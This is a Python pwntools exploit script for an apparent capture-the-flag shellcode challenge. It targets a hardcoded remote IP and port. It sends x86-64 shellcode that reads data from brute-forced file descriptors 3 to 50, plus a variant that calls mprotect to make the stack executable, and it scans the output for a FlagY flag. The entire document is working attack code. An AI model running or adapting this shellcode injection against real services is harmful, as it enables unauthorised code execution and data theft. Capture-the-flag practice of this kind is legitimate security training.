#!/usr/bin/env python3
# auto_exploit_v2_final.py
# Versaga - comprehensive auto-try for "muted_shell v2" style challenges
# Tries multiple FDs, send modes, and two shellcode strategies; searches for FlagY{...}
import os
os.environ['PWNLIB_NOTERM'] = '1'   # prevent pwntools from trying to use fileno() on weird stdout
import re
import time
from pwn import *   # requires pwntools installed

# ================= CONFIG =================
HOST = '34.252.33.37'   # <-- ضع هنا الهدف إذا اختلف
PORT = 31837
FD_MIN = 3
FD_MAX = 50
RECV_TIMEOUT = 4
TRY_SEND_MODES = ['raw', 'len_line', '4byte_le']  # raw send, length-as-text line + payload, 4-byte little-endian length prefix
LOG_PREFIX = "[auto_v2]"
# ==========================================

context.update(arch='amd64', os='linux')
context.log_level = 'info'

# === build shellcodes ===
# core: read(fd, rsp, 0x800) ; write(1, rsp, rax)
core_sc = asm("""
    xor rax, rax
    mov rsi, rsp
    mov rdx, 0x800
    syscall           /* read(fd in rdi, buf=rsp, 0x800) -> rax = bytes_read */
    mov rdx, rax
    mov rax, 1
    mov rdi, 1
    mov rsi, rsp
    syscall
""")

# mprotect variant: mprotect page(rsp) RWX ; read into rsp+0x600 ; write(1, buf, rax)
mprotect_sc = asm("""
    mov rax, rsp
    and rax, -4096
    mov rdi, rax
    mov rsi, 0x1000
    mov rdx, 7
    mov rax, 10
    syscall
    lea rsi, [rsp+0x600]
    mov rdx, 0x600
    xor rax, rax
    syscall        /* read(fd in rdi, buf=rsi, rdx) -> rax = nread */
    mov rdx, rax
    mov rax, 1
    mov rdi, 1
    lea rsi, [rsp+0x600]
    syscall
""")

# regex for FlagY{...}
flag_re = re.compile(r"(FlagY\{[^\}]{1,600}\})")

def build_sc_for_fd(fd, core):
    # prepend mov rdi, <fd>
    pre = asm(f"mov rdi, {fd}")
    return pre + core

def send_payload(p, payload, mode):
    """
    p: pwntools tube
    mode: 'raw', 'len_line', '4byte_le'
    """
    if mode == 'raw':
        p.send(payload)
    elif mode == 'len_line':
        # send ascii length + newline then raw
        p.sendline(str(len(payload)))
        p.send(payload)
    elif mode == '4byte_le':
        p.send(len(payload).to_bytes(4, 'little') + payload)
    else:
        p.send(payload)

def attempt_once(fd, core, mode):
    sc = build_sc_for_fd(fd, core)
    info(f"{LOG_PREFIX} try fd={fd} mode={mode} sc_len={len(sc)}")
    try:
        p = remote(HOST, PORT, timeout=6)
    except Exception as e:
        warning(f"{LOG_PREFIX} connect error: {e}")
        return False, f"connect-error:{e}", None

    try:
        # try read prompt (best-effort)
        try:
            prompt = p.recvuntil(b"Send your shellcode:", timeout=2)
            info(f"{LOG_PREFIX} prompt: {prompt!r}")
        except Exception:
            # ignore if no explicit prompt
            pass

        # send according to mode
        try:
            send_payload(p, sc, mode)
        except Exception as e:
            warning(f"{LOG_PREFIX} send failed: {e}")
            p.close()
            return False, f"send-failed:{e}", None

        # receive response
        try:
            out = p.recvall(timeout=RECV_TIMEOUT)
        except Exception:
            # try small wait and second attempt
            time.sleep(0.3)
            try:
                out = p.recvall(timeout=1)
            except Exception:
                out = b''

        if not out:
            info(f"{LOG_PREFIX} fd={fd} mode={mode} - no output")
            p.close()
            return False, "no-output", None

        # decode and check flag
        text = out.decode('latin-1', errors='replace')
        info(f"{LOG_PREFIX} fd={fd} OUTPUT len={len(out)}\n{text}")
        m = flag_re.search(text)
        if m:
            found = m.group(0)
            success(f"{LOG_PREFIX} FOUND FLAG (fd={fd}, mode={mode}): {found}")
            p.close()
            return True, "found", text
        else:
            # print hex head for debugging
            head = out[:512]
            hexhead = head.hex()
            info(f"{LOG_PREFIX} fd={fd} no flag match. hex head (256 chars): {hexhead[:256]}")
            p.close()
            return False, "no-flag", text

    except Exception as e:
        warning(f"{LOG_PREFIX} exception during attempt: {e}")
        try:
            p.close()
        except:
            pass
        return False, f"exception:{e}", None

def run_all():
    # 1) try core_sc with all modes and fds
    for mode in TRY_SEND_MODES:
        for fd in range(FD_MIN, FD_MAX+1):
            ok, status, out = attempt_once(fd, core_sc, mode)
            if ok:
                print("\n=== FLAG OUTPUT ===\n")
                print(out)
                return True
            # short delay between attempts
            time.sleep(0.12)

    # 2) try core_sc without length-prefix variants again (just raw) - redundant but safe
    for fd in range(FD_MIN, FD_MAX+1):
        ok, status, out = attempt_once(fd, core_sc, 'raw')
        if ok:
            print("\n=== FLAG OUTPUT ===\n")
            print(out)
            return True
        time.sleep(0.08)

    # 3) try mprotect variant (in case NX set)
    info(f"{LOG_PREFIX} Trying mprotect variant across FDs and modes")
    for mode in TRY_SEND_MODES:
        for fd in range(FD_MIN, FD_MAX+1):
            ok, status, out = attempt_once(fd, mprotect_sc, mode)
            if ok:
                print("\n=== FLAG OUTPUT ===\n")
                print(out)
                return True
            time.sleep(0.12)

    # If reached here, nothing matched
    info(f"{LOG_PREFIX} All attempts finished. No FlagY{{...}} detected.")
    print("\n=== DIAGNOSTICS ===")
    print("Tried FDs:", list(range(FD_MIN, FD_MAX+1)))
    print("Send modes:", TRY_SEND_MODES)
    print("Cores tried: read->write, mprotect->read->write")
    print("If no execution detected, try:")
    print(" - running a tiny writer shellcode (prints 'PING') to verify execution")
    print(" - increasing RECV_TIMEOUT, increasing read size in core_sc (0x800 -> 0x1000)")
    print(" - running the binary locally to check checksec/strace for seccomp/NX/PIE")
    return False

if __name__ == '__main__':
    try:
        ok = run_all()
        if not ok:
            error(f"{LOG_PREFIX} finished without finding FlagY{{}}.")
    except KeyboardInterrupt:
        print("\nInterrupted by user.")
